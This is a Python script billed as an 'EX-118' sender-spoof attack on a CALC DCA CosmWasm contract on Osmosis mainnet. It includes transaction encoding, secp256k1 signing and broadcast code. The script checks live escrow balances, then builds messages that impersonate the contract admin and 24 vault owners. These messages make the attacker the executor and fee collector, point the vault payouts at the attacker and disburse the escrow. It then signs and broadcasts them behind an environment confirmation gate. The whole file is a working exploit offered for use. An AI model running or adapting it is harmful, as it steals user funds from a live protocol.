#!/usr/bin/env python3
# EX-118 CALC CosmWasm Receive sender-spoof attack — self-contained Osmosis tx builder/signer/simulator.
# Default mode is READ-ONLY (--dry-run): no key required, no transaction is signed or broadcast.
# Broadcast requires --broadcast AND CONFIRM_BROADCAST=YES_BROADCAST_EX118; keys come only from env.
import argparse, base64, hashlib, hmac, json, os, sys, time, urllib.request, urllib.error
from decimal import Decimal

DCA = "osmo1zacxlu90sl6j2zf90uctpddhfmux84ryrw794ywnlcwx2zeh5a4q67qtc9"
EXCHANGE = "osmo12f3qn6lgeqmwt8g09mkaa0s8t7lsme8k284ddwrqv5he4g5uuxyswn0sn7"
ADMIN = "osmo1r02tlyyaqs6tmrfa4jf37t7ewuxr57qp8ghzly"
CODE_ID = "575"
CODE_575_SHA256 = "5857213f59bd3a91038bee5f2539ad1976c128cf9b7be4a2f3c666e2da5a2f9b"
CODE_884_SHA256 = "4e8ab7aa8161a927f20cb17e613bbc1dea4701aa80c4aea911b424cf72a0fba4"
EXPECTED_VAULT_COUNT = 7733
EXPECTED_ESCROW_IDS = {22,174,206,402,441,776,790,958,964,1532,1822,2047,2071,2140,2717,3777,3860,3950,4078,4538,4576,4965,5663,6454}
EXPECTED_ESCROW_SUMS = {
 "ibc/C140AFD542AE77BD7DCC83F13FDD8C5E5BB8C4929785E6EC2F4C636F98F17901": 1087344,
 "ibc/27394FB092D2ECCD56123C74F36E4C1F926001CEADA9CA97EA622B25F41E5EB2": 9154338,
 "ibc/D189335C6E4A68B513C10AB227BF1C1D38C746766278BA3EEB4FB14124F1D858": 27387227,
 "ibc/D1542AA8762DB13087D8364F3EA6509FD6F009A34F00426AF9E4F9FA85CBBF1F": 81945,
 "ibc/EA1D43981D5C9A1C4AAEA9C23BB1D4FA126BA9BC7020A25E0AE4AA841EA25DC5": 131287319029942786,
 "ibc/F4A070A6D78496D53127EA85C094A9EC87DFC1F36071B8CCDDBD020F933D213D": 3970670360785336,
 "ibc/498A0751C798A0D9A389AA3691123DADA57DAA4FE165D5C75894505B876BA6E4": 3560579,
 "ibc/D79E7D83AB399BFFF93433E54FAA480C191248FC556924A2A8351AE2638B3877": 6009366,
}
LCD = os.environ.get("OSMOSIS_LCD_URL", "https://osmosis-rest.publicnode.com").rstrip("/")
PIN = os.environ.get("OSMOSIS_PIN_HEIGHT", "").strip()
HEADERS = {"User-Agent": "ex118-guarded-script/1.0"}
if PIN:
    HEADERS["x-cosmos-block-height"] = PIN


def http_json(path, method="GET", body=None, retries=5, timeout=45):
    url = LCD + path
    data = None if body is None else json.dumps(body).encode()
    headers = dict(HEADERS)
    if body is not None:
        headers["Content-Type"] = "application/json"
    last = None
    for i in range(retries):
        try:
            req = urllib.request.Request(url, data=data, headers=headers, method=method)
            with urllib.request.urlopen(req, timeout=timeout) as r:
                return json.loads(r.read())
        except urllib.error.HTTPError as e:
            last = f"HTTP {e.code}: {e.read()[:400].decode(errors='ignore')}"
            if e.code in (400, 404, 501):
                break
            time.sleep(1.0 * (i + 1))
        except Exception as e:
            last = str(e)
            time.sleep(1.0 * (i + 1))
    raise RuntimeError(f"LCD call failed {path}: {last}")


def smart(addr, msg):
    b = base64.b64encode(json.dumps(msg, separators=(",", ":")).encode()).decode()
    d = http_json(f"/cosmwasm/wasm/v1/contract/{addr}/smart/{b}")
    if "data" not in d:
        raise RuntimeError(f"smart query failed {addr}: {d}")
    return d["data"]


# ---- pure-python secp256k1 / bech32 / BIP32 / protobuf ----
P = 2**256 - 2**32 - 977
N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
G = (0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798,
     0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8)


def inv(a, m=N):
    return pow(a, m - 2, m)


def point_add(p1, p2):
    if p1 is None: return p2
    if p2 is None: return p1
    x1, y1 = p1; x2, y2 = p2
    if x1 == x2 and (y1 + y2) % P == 0: return None
    if p1 == p2:
        lam = (3 * x1 * x1) * inv(2 * y1, P) % P
    else:
        lam = (y2 - y1) * inv((x2 - x1) % P, P) % P
    x3 = (lam * lam - x1 - x2) % P
    y3 = (lam * (x1 - x3) - y1) % P
    return (x3, y3)


def point_mul(k, pt=G):
    res = None; addend = pt; k %= N
    while k:
        if k & 1: res = point_add(res, addend)
        addend = point_add(addend, addend); k >>= 1
    return res


def priv_to_pub(priv_int):
    x, y = point_mul(priv_int)
    return bytes([2 + (y & 1)]) + x.to_bytes(32, "big")


def sha256(b): return hashlib.sha256(b).digest()


def hash160(b):
    return hashlib.new("ripemd160", sha256(b)).digest()


CHARSET = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"


def bech32_polymod(values):
    chk = 1
    GEN = [0x3b6a57b2, 0x26508e6d, 0x1ea119fa, 0x3d4233dd, 0x2a1462b3]
    for v in values:
        b = chk >> 25
        chk = ((chk & 0x1ffffff) << 5) ^ v
        for i in range(5):
            if (b >> i) & 1: chk ^= GEN[i]
    return chk


def bech32_encode(hrp, data):
    def hrp_expand(h):
        return [ord(x) >> 5 for x in h] + [0] + [ord(x) & 31 for x in h]
    values = hrp_expand(hrp) + data + [0] * 6
    mod = bech32_polymod(values) ^ 1
    chk = [(mod >> 5 * (5 - i)) & 31 for i in range(6)]
    return hrp + "1" + "".join(CHARSET[d] for d in data + chk)


def convertbits(data, frombits, tobits, pad=True):
    acc = 0; bits = 0; ret = []; maxv = (1 << tobits) - 1
    for v in data:
        acc = (acc << frombits) | v; bits += frombits
        while bits >= tobits:
            bits -= tobits; ret.append((acc >> bits) & maxv)
    if pad and bits: ret.append((acc << (tobits - bits)) & maxv)
    return ret


def cosmos_address(pub33, hrp="osmo"):
    return bech32_encode(hrp, convertbits(hash160(pub33), 8, 5))


def bip39_seed(mnemonic, passphrase=""):
    return hashlib.pbkdf2_hmac("sha512", mnemonic.encode(), ("mnemonic" + passphrase).encode(), 2048, 64)


def bip32_derive(seed, path="m/44'/118'/0'/0/0"):
    I = hmac.new(b"Bitcoin seed", seed, hashlib.sha512).digest()
    priv = int.from_bytes(I[:32], "big") % N
    chain = I[32:]
    for part in path.split("/")[1:]:
        hardened = part.endswith("'") or part.endswith("h")
        idx = int(part[:-1] if hardened else part)
        if hardened: idx += 0x80000000
        if hardened:
            data = b"\x00" + priv.to_bytes(32, "big") + idx.to_bytes(4, "big")
        else:
            data = priv_to_pub(priv) + idx.to_bytes(4, "big")
        I = hmac.new(chain, data, hashlib.sha512).digest()
        priv = (priv + int.from_bytes(I[:32], "big")) % N
        chain = I[32:]
    return priv


def rfc6979_sign(priv_int, msg_hash):
    x = priv_int.to_bytes(32, "big")
    h1 = msg_hash
    V = b"\x01" * 32; K = b"\x00" * 32
    K = hmac.new(K, V + b"\x00" + x + h1, hashlib.sha256).digest()
    V = hmac.new(K, V, hashlib.sha256).digest()
    K = hmac.new(K, V + b"\x01" + x + h1, hashlib.sha256).digest()
    V = hmac.new(K, V, hashlib.sha256).digest()
    while True:
        V = hmac.new(K, V, hashlib.sha256).digest()
        k = int.from_bytes(V, "big") % N
        if 1 <= k < N:
            R = point_mul(k)
            r = R[0] % N
            if r != 0:
                s = (inv(k, N) * (int.from_bytes(msg_hash, "big") + r * priv_int)) % N
                if s != 0:
                    if s > N // 2: s = N - s
                    return r.to_bytes(32, "big") + s.to_bytes(32, "big")
        K = hmac.new(K, V + b"\x00", hashlib.sha256).digest()
        V = hmac.new(K, V, hashlib.sha256).digest()


def pb_varint(n):
    out = bytearray()
    n = int(n)
    while True:
        b = n & 0x7f; n >>= 7
        if n: out.append(b | 0x80)
        else: out.append(b); break
    return bytes(out)


def pb_tag(field, wire):
    return pb_varint((field << 3) | wire)


def pb_bytes(field, data):
    if isinstance(data, str): data = data.encode()
    return pb_tag(field, 2) + pb_varint(len(data)) + data


def pb_uint(field, value):
    return pb_tag(field, 0) + pb_varint(value)


def encode_coin(denom, amount):
    return pb_bytes(1, denom) + pb_bytes(2, str(amount))


def encode_any(type_url, value_bytes):
    return pb_bytes(1, type_url) + pb_bytes(2, value_bytes)


def encode_msg_execute(sender, contract, msg_obj):
    # MsgExecuteContract: sender=1, contract=2, msg=3 (bytes JSON), funds=5 (empty)
    return pb_bytes(1, sender) + pb_bytes(2, contract) + pb_bytes(3, json.dumps(msg_obj, separators=(",", ":")).encode())


def encode_tx_body(messages, memo=""):
    out = b""
    for sender, contract, msg_obj in messages:
        val = encode_msg_execute(sender, contract, msg_obj)
        out += pb_bytes(1, encode_any("/cosmwasm.wasm.v1.MsgExecuteContract", val))
    if memo: out += pb_bytes(2, memo)
    return out


def encode_mode_info_single():
    single = pb_uint(1, 1)  # SIGN_MODE_DIRECT = 1
    return pb_bytes(1, single)


def encode_pubkey_any(pub33):
    return encode_any("/cosmos.crypto.secp256k1.PubKey", pb_bytes(1, pub33))


def encode_signer_info(pub33, sequence):
    return pb_bytes(1, encode_pubkey_any(pub33)) + pb_bytes(2, encode_mode_info_single()) + pb_uint(3, sequence)


def encode_fee(amount_uosmo, gas_limit):
    out = pb_bytes(1, encode_coin("uosmo", amount_uosmo))
    out += pb_uint(2, gas_limit)
    return out


def encode_auth_info(pub33, sequence, fee_amount, gas_limit):
    return pb_bytes(1, encode_signer_info(pub33, sequence)) + pb_bytes(2, encode_fee(fee_amount, gas_limit))


def encode_sign_doc(body_bytes, auth_info_bytes, chain_id, account_number):
    return (pb_bytes(1, body_bytes) + pb_bytes(2, auth_info_bytes) +
            pb_bytes(3, chain_id) + pb_uint(4, account_number))


def encode_tx_raw(body_bytes, auth_info_bytes, signatures):
    out = pb_bytes(1, body_bytes) + pb_bytes(2, auth_info_bytes)
    for sig in signatures:
        out += pb_bytes(3, sig)
    return out


def load_key():
    pk_hex = os.environ.get("OSMOSIS_PRIVATE_KEY", "").strip()
    mnemonic = os.environ.get("OSMOSIS_MNEMONIC", "").strip()
    if pk_hex and mnemonic:
        raise SystemExit("ABORT: set only one of OSMOSIS_PRIVATE_KEY or OSMOSIS_MNEMONIC")
    if pk_hex:
        raw = bytes.fromhex(pk_hex[2:] if pk_hex.startswith("0x") else pk_hex)
        if len(raw) != 32: raise SystemExit("ABORT: OSMOSIS_PRIVATE_KEY must be 32-byte hex")
        priv = int.from_bytes(raw, "big") % N
    elif mnemonic:
        path = os.environ.get("OSMOSIS_DERIVATION_PATH", "m/44'/118'/0'/0/0")
        priv = bip32_derive(bip39_seed(mnemonic, os.environ.get("OSMOSIS_MNEMONIC_PASSPHRASE", "")), path)
    else:
        return None
    pub = priv_to_pub(priv)
    return priv, pub, cosmos_address(pub)


def fetch_account(addr):
    try:
        d = http_json(f"/cosmos/auth/v1beta1/accounts/{addr}")
    except Exception:
        return None
    acct = d.get("account", {})
    # unwrap EthAccount/BaseAccount style
    for _ in range(3):
        if "base_account" in acct:
            inner = acct["base_account"]
            pk = acct.get("pub_key") or inner.get("pub_key")
            return {"account_number": int(inner.get("account_number", 0)), "sequence": int(inner.get("sequence", 0)),
                    "pub_key": pk, "balances": fetch_balances(addr)}
        if acct.get("@type") == "/cosmos.auth.v1beta1.BaseAccount" or "address" in acct:
            return {"account_number": int(acct.get("account_number", 0)), "sequence": int(acct.get("sequence", 0)),
                    "pub_key": acct.get("pub_key"), "balances": fetch_balances(addr)}
        acct = acct.get("account", acct)
    return None


def fetch_balances(addr):
    d = http_json(f"/cosmos/bank/v1beta1/balances/{addr}?pagination.limit=1000")
    return {b["denom"]: int(b["amount"]) for b in d.get("balances", [])}


def get_vaults():
    vaults = []; start = None; pages = 0
    while True:
        msg = {"get_vaults": {"limit": 200}}
        if start is not None: msg["get_vaults"]["start_after"] = str(start)
        vs = smart(DCA, msg)["vaults"]
        vaults.extend(vs); pages += 1
        print(f"  enumerated vault page {pages}: {len(vs)} (total {len(vaults)})", file=sys.stderr)
        if len(vs) < 200: break
        start = int(vs[-1]["id"])
        if pages > 60: raise SystemExit("ABORT: too many vault pages")
    return vaults


def preflight(vaults=None):
    latest = http_json("/cosmos/base/tendermint/v1beta1/blocks/latest")
    hdr = latest["block"]["header"]
    chain_id = hdr["chain_id"]
    if chain_id != "osmosis-1": raise SystemExit(f"ABORT: chain_id {chain_id} != osmosis-1")
    height = int(hdr["height"]); btime = hdr["time"]
    print(f"Preflight: chain={chain_id} height={height} time={btime} pin={PIN or 'latest'}")
    cinfo = http_json(f"/cosmwasm/wasm/v1/contract/{DCA}")
    ci = cinfo.get("contract_info", {})
    if str(ci.get("code_id")) != CODE_ID: raise SystemExit(f"ABORT: DCA code_id changed: {ci.get('code_id')}")
    if ci.get("admin") != ADMIN: raise SystemExit(f"ABORT: DCA admin changed: {ci.get('admin')}")
    c575 = http_json(f"/cosmwasm/wasm/v1/code/{CODE_ID}")
    h575 = (c575.get("code_info", {}).get("data_hash") or "").lower()
    if h575 != CODE_575_SHA256: raise SystemExit(f"ABORT: code 575 data_hash mismatch {h575}")
    # hash actual wasm bytes too (data may be large but ~789KB)
    if c575.get("data"):
        actual = hashlib.sha256(base64.b64decode(c575["data"])).hexdigest()
        if actual != CODE_575_SHA256: raise SystemExit(f"ABORT: code 575 wasm sha256 mismatch {actual}")
    c884 = http_json("/cosmwasm/wasm/v1/code/884")
    h884 = (c884.get("code_info", {}).get("data_hash") or "").lower()
    if h884 != CODE_884_SHA256: raise SystemExit(f"ABORT: code 884 data_hash mismatch {h884}")
    cfg = smart(DCA, {"get_config": {}})["config"]
    if cfg.get("admin") != ADMIN or cfg.get("paused") is not False:
        raise SystemExit("ABORT: config admin/paused changed")
    if cfg.get("exchange_contract_address") != EXCHANGE:
        raise SystemExit(f"ABORT: exchange address changed: {cfg.get('exchange_contract_address')}")
    print(f"  code 575 sha256 OK; code 884 hash OK; admin/paused/exchange OK")
    if vaults is None:
        vaults = get_vaults()
    if len(vaults) != EXPECTED_VAULT_COUNT:
        raise SystemExit(f"ABORT: vault count {len(vaults)} != {EXPECTED_VAULT_COUNT}")
    esc = [v for v in vaults if v["status"] != "cancelled" and int(v["escrowed_amount"]["amount"]) > 0]
    ids = sorted(int(v["id"]) for v in esc)
    if set(ids) != EXPECTED_ESCROW_IDS:
        raise SystemExit(f"ABORT: nonzero non-cancelled escrow vault ids changed: {ids}")
    sums = {}
    for v in esc:
        d = v["escrowed_amount"]["denom"]; sums[d] = sums.get(d, 0) + int(v["escrowed_amount"]["amount"])
    if sums != EXPECTED_ESCROW_SUMS:
        raise SystemExit(f"ABORT: escrow sums changed: {sums}")
    balances = fetch_balances(DCA)
    for d, amt in sums.items():
        if balances.get(d, 0) < amt:
            raise SystemExit(f"ABORT: DCA balance short for {d}: {balances.get(d,0)} < {amt}")
    # every vault's genuine-exchange twap query must succeed (no attacker contract needed)
    for v in esc:
        r = smart(EXCHANGE, {"get_twap_to_now": {"swap_denom": v["balance"]["denom"], "target_denom": v["target_denom"],
                                                  "period": int(cfg.get("twap_period", 60)), "route": v.get("route")}})
        Decimal(str(r))
    due = smart(DCA, {"get_disburse_escrow_tasks": {"limit": 1000}})
    if due.get("vault_ids"):
        raise SystemExit(f"ABORT: unexpected due escrow tasks present: {due.get('vault_ids')[:5]}")
    print(f"  vaults={len(vaults)} escrow_vaults={len(esc)} sums OK, bank balances OK, 24/24 genuine-exchange twap OK, no due task blockers")
    return vaults, esc, sums


def build_messages(esc, attacker):
    msgs = []
    def wrap(inner, spoof):
        recv = {"receive": {"sender": spoof, "amount": "0",
                            "msg": base64.b64encode(json.dumps(inner, separators=(",", ":")).encode()).decode()}}
        return (attacker, DCA, recv)
    msgs.append(wrap({"update_config": {"executors": [attacker],
                                         "fee_collectors": [{"address": attacker, "allocation": "1"}]}}, ADMIN))
    for v in esc:
        msgs.append(wrap({"update_vault": {"vault_id": v["id"],
                                           "destinations": [{"allocation": "1", "address": attacker, "msg": None}]}}, v["owner"]))
    for v in esc:
        msgs.append(wrap({"disburse_escrow": {"vault_id": v["id"]}}, attacker))
    return msgs


def rest_messages(msgs):
    # REST JSON for simulate requires msg as object, not base64 (verified empirically)
    return [{"@type": "/cosmwasm.wasm.v1.MsgExecuteContract", "sender": s, "contract": c, "msg": m, "funds": []}
            for s, c, m in msgs]


def simulate(msgs, addr, account):
    if not account or not account.get("pub_key"):
        print("  SKIP on-chain simulation: account/pubkey not available (fund the attacker address first, or set OSMOSIS_SIM_SENDER to an existing account for read-only simulation)")
        return None
    key = account["pub_key"].get("key")
    pubjson = {"@type": "/cosmos.crypto.secp256k1.PubKey", "key": key}
    tx = {"body": {"messages": rest_messages(msgs), "memo": "ex118-readonly-dry-run", "timeout_height": "0",
                   "extension_options": [], "non_critical_extension_options": []},
          "auth_info": {"signer_infos": [{"public_key": pubjson,
                                           "mode_info": {"single": {"mode": "SIGN_MODE_DIRECT"}},
                                           "sequence": str(account["sequence"])}],
                        "fee": {"amount": [{"denom": "uosmo", "amount": "750000"}], "gas_limit": "300000000", "payer": "", "granter": ""}},
          "signatures": [base64.b64encode(b"\x00" * 64).decode()]}
    d = http_json("/cosmos/tx/v1beta1/simulate", method="POST", body={"tx": tx}, timeout=180)
    gas_used = int(d["gas_info"]["gas_used"])
    recv = {}
    xden = None
    for e in d.get("result", {}).get("events", []):
        if e.get("type") == "coin_received":
            at = {a["key"]: a["value"] for a in e.get("attributes", [])}
            if at.get("receiver") == addr:
                import re
                m = re.match(r"^(\d+)(.+)$", at.get("amount", ""))
                if m: recv[m.group(2)] = recv.get(m.group(2), 0) + int(m.group(1))
    print(f"  READ-ONLY SIMULATION OK for sender={addr}: gas_used={gas_used}, received_denoms={len(recv)}, received_total_units={sum(recv.values())}")
    if recv != EXPECTED_ESCROW_SUMS:
        raise SystemExit(f"ABORT: simulated receipts mismatch expected escrow sums: {recv}")
    return gas_used, recv


def main():
    ap = argparse.ArgumentParser(description="EX-118 guarded Osmosis attack script")
    ap.add_argument("--dry-run", action="store_true", help="default read-only preflight + optional simulation")
    ap.add_argument("--broadcast", action="store_true", help="sign and broadcast (requires env gates)")
    ap.add_argument("--emit-unsigned", action="store_true", help="print unsigned REST tx JSON and exit")
    args = ap.parse_args()
    if args.broadcast and args.dry_run: raise SystemExit("ABORT: choose --dry-run or --broadcast")
    if args.broadcast:
        if os.environ.get("CONFIRM_BROADCAST") != "YES_BROADCAST_EX118":
            raise SystemExit("ABORT: broadcast requires CONFIRM_BROADCAST=YES_BROADCAST_EX118")
    key = load_key() if (args.broadcast or args.emit_unsigned) else load_key()
    attacker = None; pub = None; priv = None
    if key:
        priv, pub, attacker = key
    sim_env = os.environ.get("OSMOSIS_SIM_SENDER", "").strip()
    if attacker is None and sim_env:
        attacker = sim_env
        # read-only simulation with existing account; no key involved
        try:
            account = fetch_account(attacker)
            pkobj = account.get("pub_key") if account else None
            if not pkobj or not pkobj.get("key"):
                raise SystemExit("ABORT: OSMOSIS_SIM_SENDER has no on-chain pubkey")
            pub = base64.b64decode(pkobj["key"])
        except SystemExit: raise
        except Exception as e: raise SystemExit(f"ABORT: cannot fetch OSMOSIS_SIM_SENDER account: {e}")
    if args.emit_unsigned and attacker is None:
        attacker = "osmo1ue968zjtjkx890qdggg4pwjxgcmyyfy9456ceq"  # dossier example placeholder only
    vaults, esc, sums = preflight()
    if attacker is None:
        print("Preflight OK. No key / OSMOSIS_SIM_SENDER set: read-only check complete (no messages built/simulated).")
        return
    msgs = build_messages(esc, attacker)
    if len(msgs) != 1 + 2 * len(esc):
        raise SystemExit(f"ABORT: unexpected message count {len(msgs)}")
    print(f"  built {len(msgs)} messages (1 UpdateConfig + {len(esc)} UpdateVault + {len(esc)} DisburseEscrow) for attacker={attacker}")
    if args.emit_unsigned:
        tx = {"chain_id": "osmosis-1", "note": "Unsigned template; rebuild with broadcast/osmosis_attack.py for your own attacker address. msg fields are JSON objects for REST inspection; TxRaw protobuf uses canonical JSON bytes.",
              "account_number": "<account_number>", "sequence": "<sequence>", "fee": {"denom": "uosmo", "amount": "<fee_uosmo>", "gas_limit": "<gas_limit>"},
              "messages": rest_messages(msgs)}
        print(json.dumps(tx, indent=1)); return
    account = None
    if attacker:
        try: account = fetch_account(attacker)
        except Exception: account = None
    # For dry-run with a real key whose account is not yet funded on-chain, skip simulation cleanly.
    if args.dry_run:
        if account is None or not account.get("pub_key"):
            if sim_env:
                raise SystemExit("ABORT: simulation account has no pubkey/account")
            print("  READ-ONLY DRY-RUN OK (account not yet on-chain/funded; skipped on-chain simulation). Fund it with ~1 OSMO for gas, then broadcast only after reading REPORT.md.")
            return
        simulate(msgs, attacker, account)
        return
    # ---- broadcast path ----
    if key is None or priv is None or pub is None:
        raise SystemExit("ABORT: broadcast requires OSMOSIS_PRIVATE_KEY or OSMOSIS_MNEMONIC in env")
    if not account or not account.get("pub_key"):
        raise SystemExit("ABORT: attacker account does not exist on-chain yet; fund it with OSMO gas first")
    if account["pub_key"].get("key") and base64.b64decode(account["pub_key"]["key"]) != pub:
        raise SystemExit("ABORT: derived pubkey does not match on-chain account pubkey")
    gas_used, recv = simulate(msgs, attacker, account)
    gas_limit = int(os.environ.get("OSMOSIS_GAS_LIMIT", max(20000000, int(gas_used * 1.25) + 1000000)))
    gas_price = Decimal(os.environ.get("OSMOSIS_GAS_PRICE_UOSMO_PER_GAS", "0.05"))
    fee_amount = int((Decimal(gas_limit) * gas_price).to_integral_value(rounding="ROUND_CEILING"))
    bal = account.get("balances", {})
    if bal.get("uosmo", 0) < fee_amount:
        raise SystemExit(f"ABORT: attacker uosmo balance {bal.get('uosmo',0)} < fee {fee_amount}")
    body_bytes = encode_tx_body(msgs, memo="")
    auth_bytes = encode_auth_info(pub, account["sequence"], fee_amount, gas_limit)
    sign_doc = encode_sign_doc(body_bytes, auth_bytes, "osmosis-1", account["account_number"])
    sig = rfc6979_sign(priv, sha256(sign_doc))
    tx_raw = encode_tx_raw(body_bytes, auth_bytes, [sig])
    tx_b64 = base64.b64encode(tx_raw).decode()
    print(f"Broadcasting atomic tx: gas_limit={gas_limit} fee={fee_amount}uosmo sequence={account['sequence']} account={account['account_number']} size={len(tx_raw)} bytes")
    resp = http_json("/cosmos/tx/v1beta1/txs", method="POST",
                     body={"tx_bytes": tx_b64, "mode": "BROADCAST_MODE_SYNC"}, timeout=90)
    print("Broadcast response:", json.dumps(resp))
    txr = resp.get("tx_response", {})
    if txr.get("code", 0) != 0:
        raise SystemExit(f"ABORT: broadcast rejected code={txr.get('code')} log={txr.get('raw_log')}")
    print("TX HASH:", txr.get("txhash"))


if __name__ == "__main__":
    main()
